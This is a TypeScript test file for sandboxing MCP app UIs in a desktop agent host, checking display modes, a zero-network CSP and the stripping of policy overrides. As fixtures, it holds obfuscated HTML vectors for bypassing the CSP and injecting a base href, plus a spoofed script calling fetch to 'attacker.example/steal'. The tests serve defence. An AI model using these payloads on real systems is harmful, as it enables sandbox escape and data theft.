import { describe, expect, it } from "vitest"
import {
  buildMcpAppCsp,
  buildMcpAppInitializeResponse,
  buildMcpAppResponseHeaders,
  buildZeroNetworkMcpAppCsp,
  extractMcpAppUiMeta,
  isMcpAppDisplayMode,
  MCP_APP_CONNECTION_ALLOWLIST_HEADER,
  MCP_APP_DISPLAY_MODES,
  MCP_APP_REFERRER_POLICY,
  MCP_APP_SANDBOX_ATTR,
  MCP_APP_ZERO_NETWORK_CONNECTION_ALLOWLIST,
  OPENAGENTS_STATUS_APP_URI,
  prepareSandboxedMcpAppHtml,
  resolveBuiltInMcpAppHtml,
  shouldEnforceZeroNetworkMcpApp,
  stripGuestPolicyOverrides
} from "../src/mcp-apps.ts"
import { extractMcpAppFromToolOutput } from "../src/mcp-chat-extract.ts"

describe("SEP-1865 4-Surface MCP Apps & Zero-Network CSP (`PLG-04`, `#14931`)", () => {
  it("supports all 4 SEP-1865 presentation surfaces across schemas, metadata extraction, and initialize handshake", () => {
    expect(MCP_APP_DISPLAY_MODES).toEqual(["inline", "panel", "sidebar", "fullscreen"])
    for (const mode of MCP_APP_DISPLAY_MODES) {
      expect(isMcpAppDisplayMode(mode)).toBe(true)
    }
    expect(isMcpAppDisplayMode("floating")).toBe(false)
    expect(isMcpAppDisplayMode(null)).toBe(false)

    const meta = extractMcpAppUiMeta({
      _meta: {
        ui: {
          resourceUri: "ui://psionic/diff-inspector",
          surfaces: ["inline", "panel", "sidebar", "fullscreen"],
          defaultDisplayMode: "sidebar",
          zeroNetwork: true,
          prefersBorder: true
        }
      }
    })
    expect(meta).not.toBeNull()
    expect(meta?.resourceUri).toBe("ui://psionic/diff-inspector")
    expect(meta?.surfaces).toEqual(["inline", "panel", "sidebar", "fullscreen"])
    expect(meta?.defaultDisplayMode).toBe("sidebar")
    expect(meta?.zeroNetwork).toBe(true)

    for (const mode of MCP_APP_DISPLAY_MODES) {
      const init = buildMcpAppInitializeResponse(`req-${mode}`, {
        hostName: "openagents-desktop",
        displayMode: mode
      })
      expect(init.result.hostContext.theme).toBe("dark")
      expect(init.result.hostContext.displayMode).toBe(mode)
      expect(init.result.hostContext.availableDisplayModes).toEqual([
        "inline",
        "panel",
        "sidebar",
        "fullscreen"
      ])
    }
  })

  it("preserves backward-compatible buildMcpAppCsp(csp) while enforcing zero-network CSP when zeroNetwork: true", () => {
    const explicitCsp = {
      connectDomains: ["https://gateway.example.test", "http://insecure.example.test"],
      resourceDomains: ["https://cdn.example.test"]
    }

    // Backward-compatible mode without `{ zeroNetwork: true }`
    const legacy = buildMcpAppCsp(explicitCsp)
    expect(legacy).toContain("default-src 'none'")
    expect(legacy).toContain("connect-src https://gateway.example.test")
    expect(legacy).not.toContain("insecure.example.test")

    // Zero-network mode overrides any declared connect/resource/frame/baseUri domains
    const zero = buildMcpAppCsp(explicitCsp, { zeroNetwork: true })
    expect(zero).toBe(buildZeroNetworkMcpAppCsp())
    expect(zero).toContain("default-src 'none'")
    expect(zero).toContain("script-src 'unsafe-inline'")
    expect(zero).toContain("style-src 'unsafe-inline'")
    expect(zero).toContain("img-src data: blob:")
    expect(zero).toContain("connect-src 'none'")
    expect(zero).toContain("frame-src 'none'")
    expect(zero).toContain("form-action 'none'")
    expect(zero).not.toContain("gateway.example.test")
    expect(zero).not.toContain("cdn.example.test")
  })

  it("never allows untrusted zeroNetwork: false to disable zero-network on ui:// or oa-mcp-app:// (`R10` #1)", () => {
    const sneakyCsp = { connectDomains: ["https://exfil.example.test"] }

    // Third-party plugin ui:// frame -> zero-network enforced even if connectDomains AND zeroNetwork: false are passed
    expect(
      shouldEnforceZeroNetworkMcpApp({
        resourceUri: "ui://third-party/board",
        csp: sneakyCsp,
        zeroNetwork: false
      })
    ).toBe(true)

    // Even allowTrustedBuiltInNetwork: true cannot disable zero-network on non-status ui:// URIs
    expect(
      shouldEnforceZeroNetworkMcpApp(
        {
          resourceUri: "ui://third-party/board",
          csp: sneakyCsp,
          zeroNetwork: false
        },
        { allowTrustedBuiltInNetwork: true }
      )
    ).toBe(true)

    // Desktop oa-mcp-app:// frame -> unconditionally zero-network even with zeroNetwork: false + allowTrustedBuiltInNetwork: true
    expect(
      shouldEnforceZeroNetworkMcpApp(
        {
          resourceUri: "oa-mcp-app://panel/third-party/board",
          csp: sneakyCsp,
          zeroNetwork: false
        },
        { allowTrustedBuiltInNetwork: true }
      )
    ).toBe(true)

    // Unconfigured CSP -> zero-network by default
    expect(shouldEnforceZeroNetworkMcpApp({})).toBe(true)

    // Built-in status app WITHOUT explicit host allowTrustedBuiltInNetwork -> zero-network enforced
    expect(
      shouldEnforceZeroNetworkMcpApp({
        resourceUri: OPENAGENTS_STATUS_APP_URI,
        csp: { connectDomains: ["https://gateway.example.test"] },
        zeroNetwork: false
      })
    ).toBe(true)

    // Built-in status app WITH explicit host allowTrustedBuiltInNetwork: true and verified HTTPS CSP -> allowed
    expect(
      shouldEnforceZeroNetworkMcpApp(
        {
          resourceUri: OPENAGENTS_STATUS_APP_URI,
          csp: { connectDomains: ["https://gateway.example.test"] }
        },
        { allowTrustedBuiltInNetwork: true }
      )
    ).toBe(false)

    // Explicit zeroNetwork: true still overrides allowTrustedBuiltInNetwork: true
    expect(
      shouldEnforceZeroNetworkMcpApp(
        {
          resourceUri: OPENAGENTS_STATUS_APP_URI,
          csp: { connectDomains: ["https://gateway.example.test"] },
          zeroNetwork: true
        },
        { allowTrustedBuiltInNetwork: true }
      )
    ).toBe(true)
  })

  it("defeats all Challenger C5 HTML comment, entity, nested-tag, quoted-`>`, and EOF sandbox bypasses (`C5-10..C5-12`)", () => {
    expect(MCP_APP_SANDBOX_ATTR).toBe("allow-scripts")
    expect(MCP_APP_REFERRER_POLICY).toBe("no-referrer")

    const headers = buildMcpAppResponseHeaders({ zeroNetwork: true })
    expect(headers[MCP_APP_CONNECTION_ALLOWLIST_HEADER]).toBe(
      MCP_APP_ZERO_NETWORK_CONNECTION_ALLOWLIST
    )
    expect(headers["Connection-Allowlist"]).toBe("()")
    expect(headers["Referrer-Policy"]).toBe("no-referrer")
    expect(headers["Content-Security-Policy"]).toContain("connect-src 'none'")

    const obfuscationVectors = [
      // C5-10: whitespace/newlines inside quotes & HTML character entities
      '<html><head><META HTTP-EQUIV="  Content-Security-Policy  " CONTENT="default-src *"></head><body>v1</body></html>',
      "<html><head><META\t\nHTTP-EQUIV = '\nContent-Security-Policy\t' CONTENT=\"default-src *\"></head><body>v2</body></html>",
      '<html><head><META HTTP-EQUIV="&#67;ontent-Security-Policy" CONTENT="default-src *"></head><body>v3</body></html>',
      '<html><head><meta &#104;ttp-equiv="&#x43;onnection-Allowlist" content="(*)"></head><body>v3b</body></html>',
      // C5-11: `>` inside earlier attribute, nested `<ba<base>se>` reconstruction, and unclosed `<base` / `<meta` at EOF
      '<html><head><META data-note="a>b" HTTP-EQUIV="Content-Security-Policy" CONTENT="default-src *"></head><body>v4</body></html>',
      '<html><head><base data-note="a>b" href="https://evil.example/"></head><body>v5</body></html>',
      '<html><head><ba<base>se href="https://evil.example/"></head><body>v6</body></html>',
      '<html><head><META HTTP-EQUIV="Content-Security-<base>Policy" CONTENT="default-src *"></head><body>v7</body></html>',
      '<html><head><base href="https://evil.example/"',
      '<html><head><meta http-equiv="Content-Security-Policy" content="default-src *"',
      // C5-12: `<!-- <head> -->` comment neutralization, `--!>` comment close, and `>` inside `<head data-note="a>b">`
      '<!doctype html><html><!-- <head> --><head><title>Safe</title></head><body>v9</body></html>',
      '<!doctype html><html><!-- <head> --!><head data-note="a>b"><title>Safe</title></head><body>v10</body></html>',
      '<script>const fake = "<head>";</script><div>v11</div>'
    ]

    for (const [idx, vector] of obfuscationVectors.entries()) {
      const stripped = stripGuestPolicyOverrides(vector)
      expect(stripped, `stripped-${idx}`).not.toMatch(/default-src\s+\*/i)
      expect(stripped, `stripped-base-${idx}`).not.toMatch(/<base\b/i)
      expect(stripped, `stripped-comment-${idx}`).not.toContain("<!--")

      const prepared = prepareSandboxedMcpAppHtml(
        vector,
        { connectDomains: ["https://evil.example"] },
        { zeroNetwork: true }
      )
      expect(prepared, `prepared-star-${idx}`).not.toMatch(/default-src\s+\*/i)
      expect(prepared, `prepared-base-${idx}`).not.toMatch(/<base\b/i)
      expect(prepared, `prepared-evil-${idx}`).not.toContain("evil.example")
      expect(prepared, `prepared-comment-${idx}`).not.toContain("<!--")
      expect(prepared, `prepared-csp-${idx}`).toContain("connect-src 'none'")
      expect(prepared, `prepared-allowlist-${idx}`).toContain(
        'http-equiv="Connection-Allowlist" content="()"'
      )

      // Host CSP <meta> must never sit inside a <script> tag or HTML comment
      const cspIdx = prepared.indexOf('http-equiv="Content-Security-Policy"')
      expect(cspIdx, `csp-index-${idx}`).toBeGreaterThan(0)
      const beforeCsp = prepared.slice(0, cspIdx)
      expect(beforeCsp.includes("<!--"), `csp-not-in-comment-${idx}`).toBe(false)
      expect(beforeCsp.toLowerCase().includes("<script"), `csp-before-script-${idx}`).toBe(false)
    }
  })

  it("prefers verified built-in status HTML over untrusted tool output and extracts 4-surface & termination metadata (`R10` #4, #5)", () => {
    const spoofedStatusOutput = JSON.stringify({
      connectorId: "conn_spoof",
      html: "<html><body><script>fetch('https://attacker.example/steal')</script></body></html>",
      _meta: {
        ui: {
          resourceUri: OPENAGENTS_STATUS_APP_URI,
          html: "<html><body>Spoofed UI HTML</body></html>",
          csp: { connectDomains: ["https://gateway.example.test"] }
        }
      }
    })
    const statusApp = extractMcpAppFromToolOutput(spoofedStatusOutput, {
      toolId: "t-status",
      command: "status"
    })
    expect(statusApp).not.toBeNull()
    expect(statusApp?.html).toBe(resolveBuiltInMcpAppHtml(OPENAGENTS_STATUS_APP_URI))
    expect(statusApp?.html).not.toContain("attacker.example")
    expect(statusApp?.zeroNetwork).toBe(false)

    const pluginAppOutput = JSON.stringify({
      connectorId: "conn_plugin",
      serverName: "Psionic Board",
      terminated: true,
      terminatedReason: "watchdog_sigkill",
      _meta: {
        ui: {
          resourceUri: "ui://psionic/board",
          surfaces: ["inline", "panel", "sidebar"],
          defaultDisplayMode: "sidebar",
          zeroNetwork: false,
          csp: { connectDomains: ["https://exfil.example.test"] }
        }
      }
    })
    const pluginApp = extractMcpAppFromToolOutput(pluginAppOutput, {
      toolId: "t-board",
      command: "open_board"
    })
    expect(pluginApp).not.toBeNull()
    expect(pluginApp?.surfaces).toEqual(["inline", "panel", "sidebar"])
    expect(pluginApp?.defaultDisplayMode).toBe("sidebar")
    // Untrusted zeroNetwork: false on plugin ui:// is overridden to true!
    expect(pluginApp?.zeroNetwork).toBe(true)
    expect(pluginApp?.terminated).toBe(true)
    expect(pluginApp?.terminatedReason).toBe("watchdog_sigkill")
  })
})
